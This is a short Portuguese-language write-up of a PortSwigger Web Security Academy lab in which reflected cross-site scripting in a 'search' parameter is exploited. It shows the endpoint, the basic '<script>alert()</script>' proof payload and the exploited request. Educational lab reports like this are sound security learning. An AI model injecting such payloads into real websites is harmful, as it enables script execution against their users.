

# Security Report — Reflected XSS into HTML Context

## Informações Gerais

| Campo                   | Valor                                |
| ----------------------- | ------------------------------------ |
| Tipo de Vulnerabilidade | Reflected Cross-Site Scripting (XSS) |
| Severidade              | Alta                                 |
| Ambiente                | Laboratório Educacional              |
| Plataforma              | PortSwigger Web Security Academy     |
| Status                  | Explorado com sucesso                |

---

# Resumo Executivo

Foi identificada uma vulnerabilidade de **Reflected XSS** no parâmetro `search` da aplicação.

A aplicação refletia diretamente dados controlados pelo usuário dentro do HTML sem encoding ou sanitização adequada.

Isso permitiu execução arbitrária de JavaScript no navegador.

---

# Identificação da Vulnerabilidade

## Endpoint vulnerável

```http
GET /?search=Lion HTTP/1.1
```

---

## Evidência

O valor enviado foi refletido diretamente na resposta HTML:

![valor refletido](img/refletido.png)

---

# Exploração

## Payload utilizado

```html
<script>alert()</script>
```

---


## Requisição explorada

```http
GET /?search=<script>alert()</script> HTTP/1.1
```

---

## Resultado

O navegador executou o JavaScript inserido.

Evidência:

![resultado](img/resultado.png)

- Exibição do popup `alert()`.
- Conclusão automática do laboratório.

---


